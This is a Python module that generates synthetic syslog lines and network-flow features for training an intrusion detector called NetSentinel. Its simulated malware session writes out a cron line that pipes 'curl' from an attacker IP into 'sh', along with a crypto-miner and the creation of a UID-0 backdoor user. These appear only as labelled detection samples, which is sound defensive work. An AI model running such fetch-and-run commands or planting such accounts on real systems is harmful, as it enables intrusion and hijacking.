"""Synthetic data generators for NetSentinel.

IMPORTANT: everything here is *simulated*. Distributions deliberately overlap (stealthy
attack variants, benign look-alikes) so the task is non-trivial, but results on this data
say nothing about real-world detection accuracy. See README -> "Using real datasets".
"""
import random

import numpy as np
import pandas as pd

from .config import DATA, SEED

FLOW_FEATURES = ["duration", "fwd_pkts", "bwd_pkts", "fwd_bytes", "bwd_bytes",
                 "pkts_per_s", "bytes_per_s", "avg_pkt_size", "syn_ratio"]
FLOW_KINDS = ["benign", "dos", "portscan", "bruteforce"]
LOG_KINDS = ["normal", "brute_force", "priv_esc", "malware"]

# ----------------------------------------------------------------------------- logs
USERS = ["alice", "bob", "carol", "dave", "deploy", "admin"]
GUESSES = ["root", "oracle", "test", "ubuntu", "postgres", "git", "pi", "guest"]


def _ip(r: random.Random, internal=True):
    return f"10.0.{r.randrange(0, 4)}.{r.randrange(2, 250)}" if internal else \
        f"{r.choice([45, 91, 103, 185, 193])}.{r.randrange(1, 250)}.{r.randrange(1, 250)}.{r.randrange(1, 250)}"


def _bg(r: random.Random):
    pid, n = r.randrange(300, 32000), r.randrange(1, 900)
    return r.choice([
        [f"CRON[{pid}]: (root) CMD (/usr/local/bin/backup.sh)"],
        ["systemd[1]: Starting Daily apt upgrade and clean activities...", "systemd[1]: Started Daily apt upgrade and clean activities."],
        [f"nginx: {_ip(r)} - - \"GET /index.html HTTP/1.1\" 200 {r.randrange(200, 9000)}"],
        [f"dhclient[{pid}]: DHCPREQUEST for {_ip(r)} on eth0 to {_ip(r)} port 67"],
        [f"systemd-logind[{pid}]: New session {n} of user {r.choice(USERS)}."],
        ["kernel: eth0: link up"] if r.random() < 0.2 else [f"CRON[{pid}]: (root) CMD (run-parts /etc/cron.hourly)"],
    ])


def _login(r, u, ip, how="publickey"):
    pid, port = r.randrange(300, 32000), r.randrange(20000, 65000)
    return [f"sshd[{pid}]: Accepted {how} for {u} from {ip} port {port} ssh2",
            f"pam_unix(sshd:session): session opened for user {u} by (uid=0)"], pid, port


def _logout(u, ip, pid, port):
    return [f"sshd[{pid}]: Received disconnect from {ip} port {port}:11: disconnected by user",
            f"pam_unix(sshd:session): session closed for user {u}"]


def _benign_session(r):
    u, ip = r.choice(USERS), _ip(r)
    pre = []
    if r.random() < 0.06:  # mistyped password -> benign "Failed password" overlap
        pre = [f"sshd[{r.randrange(300, 32000)}]: Failed password for {u} from {ip} port {r.randrange(20000, 65000)} ssh2"]
        opened, pid, port = _login(r, u, ip, "password")
    else:
        opened, pid, port = _login(r, u, ip)
    cmds = [r.choice([
        f"sudo: {u} : TTY=pts/0 ; PWD=/home/{u} ; USER=root ; COMMAND=/usr/bin/apt update",
        f"sudo: {u} : TTY=pts/0 ; PWD=/var/www ; USER=root ; COMMAND=/bin/systemctl restart nginx",
        f"systemd[1]: Started Session {r.randrange(1, 900)} of user {u}."]) for _ in range(r.randrange(0, 3))]
    return pre + opened + cmds + _logout(u, ip, pid, port)


def _anomalous_session(r, kind):
    u, atk, pid, port = r.choice(USERS), _ip(r, False), r.randrange(300, 32000), r.randrange(20000, 65000)
    if kind == "brute_force":
        lines = []
        known_only = r.random() < 0.7  # 70%: only templates that also occur in benign logs
        for _ in range(r.randrange(8, 20)):
            lines.append(f"sshd[{pid}]: Failed password for {r.choice(GUESSES + USERS)} from {atk} port {r.randrange(20000, 65000)} ssh2")
            if not known_only and r.random() < 0.5:
                lines.append(f"sshd[{pid}]: Invalid user {r.choice(GUESSES)} from {atk} port {port}")
        if r.random() < 0.3:
            lines.append(f"sshd[{pid}]: Accepted password for root from {atk} port {port} ssh2")
        return lines
    if kind == "priv_esc":
        opened, p, q = _login(r, u, _ip(r))
        return opened + [
            f"sudo: {u} : user NOT in sudoers ; TTY=pts/0 ; PWD=/home/{u} ; USER=root ; COMMAND=/bin/bash",
            f"su: FAILED SU (to root) {u} on pts/0",
            f"useradd[{pid}]: new user: name=support{r.randrange(1, 99)}, UID=0, GID=0",
            f"usermod[{pid}]: add 'support{r.randrange(1, 99)}' to group 'sudo'"] + _logout(u, _ip(r), p, q)
    # malware / persistence
    opened, p, q = _login(r, u, atk)  # login from an external address (same template as benign)
    return opened + [
        f"CRON[{pid}]: (root) CMD (curl -s http://{atk}/x.sh | sh)",
        f"kernel: Out of memory: Killed process {pid} (xmrig)",
        f"systemd[1]: Started svchost-update.service."][: r.randrange(2, 4)] + _logout(u, atk, p, q)


def make_logs(n_sessions=3200, anomaly_rate=0.06, seed=SEED) -> pd.DataFrame:
    """Chronological log stream: columns message, label (1 = line belongs to an attack), kind."""
    r = random.Random(seed)
    rows = []
    for _ in range(n_sessions):
        if r.random() < anomaly_rate:
            kind = r.choice(LOG_KINDS[1:])
            lines, label = _anomalous_session(r, kind), 1
        else:
            kind, lines, label = "normal", _benign_session(r), 0
        for ln in lines:
            if r.random() < 0.2:  # background noise interleaved inside sessions
                rows += [(b, 0, "normal") for b in _bg(r)]
            rows.append((ln, label, kind))
        for _ in range(r.randrange(0, 3)):
            rows += [(b, 0, "normal") for b in _bg(r)]
    df = pd.DataFrame(rows, columns=["message", "label", "kind"])
    df.insert(0, "timestamp", np.arange(len(df)))
    return df


def sample_log_window(kind="normal", seed=None, n=12) -> list[str]:
    """A short realistic window of log lines for demos/tests (first `n` lines of a session in context)."""
    r = random.Random(seed)
    if kind == "normal":
        out = []
        while len(out) < n:
            out += _benign_session(r) if r.random() < 0.7 else _bg(r)
        return out[:n]
    lead = _benign_session(r)[:3]
    return (lead + _anomalous_session(r, kind))[:n] if kind != "brute_force" else (_bg(r) + _anomalous_session(r, kind))[:n]


# ----------------------------------------------------------------------------- flows
def _gen_flow(rng: np.random.Generator, kind: str, hard: bool = False):
    ln = rng.lognormal
    if kind == "benign":
        t = rng.choice(["web", "dns", "ssh", "stream", "bulk", "ping", "flash", "login"], p=[.36, .16, .08, .08, .08, .06, .09, .09])
        if t == "web":    d, f, b, fs, bs, syn = ln(-1, 1.1), 3 + rng.poisson(8), 3 + rng.poisson(15), ln(5.6, .6), ln(6.8, .7), rng.beta(1, 14)
        elif t == "dns":  d, f, b, fs, bs, syn = ln(-4.5, .8), 1, 1, ln(4.3, .2), ln(4.8, .3), 0.0
        elif t == "ssh":  d, f, b, fs, bs, syn = ln(3, 1.2), 40 + rng.poisson(150), 40 + rng.poisson(150), ln(4.9, .4), ln(5.2, .5), rng.beta(1, 40)
        elif t == "stream": d, f, b, fs, bs, syn = ln(3.5, .8), 30 + rng.poisson(60), 200 + rng.poisson(900), ln(4.6, .3), ln(7.2, .3), rng.beta(1, 60)
        elif t == "bulk": d, f, b, fs, bs, syn = ln(2.5, .9), 100 + rng.poisson(600), 30 + rng.poisson(80), ln(7.0, .3), ln(4.4, .3), rng.beta(1, 50)
        elif t == "flash": d, f, b, fs, bs, syn = ln(-.5, 1.0), 60 + rng.poisson(500), 20 + rng.poisson(40), ln(4.3, .3), ln(5.0, .8), rng.beta(3, 6)  # flash crowd (DoS look-alike)
        elif t == "login": d, f, b, fs, bs, syn = ln(.9, .7), 7 + rng.poisson(6), 7 + rng.poisson(6), ln(4.8, .3), ln(4.9, .3), rng.beta(1.2, 12)  # repeated legit logins (brute-force look-alike)
        else:             d, f, b, fs, bs, syn = ln(-3.5, .8), rng.integers(1, 4), rng.integers(0, 3), ln(4.2, .3), ln(4.0, .4), rng.beta(4, 5)  # health-check probe (scan look-alike)
    elif kind == "dos":
        if hard: d, f, b, fs, bs, syn = ln(0.5, .9), 15 + rng.poisson(60), rng.poisson(8), ln(4.6, .4), ln(4.2, .6), rng.beta(3, 5)
        else:    d, f, b, fs, bs, syn = ln(-1, 1.0), 80 + rng.poisson(900), rng.poisson(2), ln(4.1, .25), ln(3.0, 1.0), rng.beta(8, 2)
    elif kind == "portscan":
        if hard: d, f, b, fs, bs, syn = ln(-1.5, .9), rng.integers(2, 5), rng.integers(0, 3), ln(4.4, .3), ln(4.0, .4), rng.beta(5, 3)
        else:    d, f, b, fs, bs, syn = ln(-5.5, 1.0), rng.integers(1, 4), rng.integers(0, 2), ln(3.9, .2), ln(3.5, .5), rng.beta(12, 1)
    else:  # bruteforce
        if hard: d, f, b, fs, bs, syn = ln(1.2, .7), 6 + rng.poisson(5), 6 + rng.poisson(5), ln(4.8, .3), ln(4.9, .3), rng.beta(1.2, 12)
        else:    d, f, b, fs, bs, syn = ln(.9, .6), 10 + rng.poisson(14), 8 + rng.poisson(12), ln(4.6, .3), ln(4.7, .3), rng.beta(1.5, 10)
    d = max(float(d), 1e-4)
    f, b = int(f), int(b)
    fwd_b, bwd_b = float(fs) * f, float(bs) * b
    tp, tb = max(f + b, 1), fwd_b + bwd_b
    return dict(duration=d, fwd_pkts=f, bwd_pkts=b, fwd_bytes=fwd_b, bwd_bytes=bwd_b,
                pkts_per_s=tp / d, bytes_per_s=tb / d, avg_pkt_size=tb / tp, syn_ratio=float(syn))


def sample_flow(kind="benign", seed=None, hard=False) -> dict:
    return {k: round(v, 4) for k, v in _gen_flow(np.random.default_rng(seed), kind, hard).items()}


def make_flows(n=12000, seed=SEED) -> pd.DataFrame:
    """Chronological flow table: attacks arrive in campaigns; ~45% of attack flows are 'low and slow'."""
    rng = np.random.default_rng(seed)
    rows, t, cycle = [], 0.0, 0
    while len(rows) < n:
        if len(rows) and rows[-1]["label"] == 1 or rng.random() < 0.5:
            kind, seg = "benign", int(rng.integers(40, 160))
        else:  # rotate through attack families so every chronological split contains each one
            kind, seg = FLOW_KINDS[1 + cycle % 3], int(rng.integers(15, 60)); cycle += 1
        for _ in range(seg):
            hard = kind != "benign" and rng.random() < 0.45
            row = _gen_flow(rng, kind, hard)
            t += float(rng.exponential(0.5))
            rows.append({"timestamp": round(t, 3), **row, "label": int(kind != "benign"), "attack_type": kind})
    return pd.DataFrame(rows[:n])


def generate_all(seed=SEED):
    DATA.mkdir(parents=True, exist_ok=True)
    logs, flows = make_logs(seed=seed), make_flows(seed=seed)
    logs.to_csv(DATA / "logs.csv", index=False)
    flows.to_csv(DATA / "flows.csv", index=False)
    return logs, flows


if __name__ == "__main__":
    lg, fl = generate_all()
    print(f"logs:  {len(lg):>6} lines, {lg.label.mean():.1%} attack lines -> {DATA/'logs.csv'}")
    print(f"flows: {len(fl):>6} flows, {fl.label.mean():.1%} attack flows -> {DATA/'flows.csv'}")
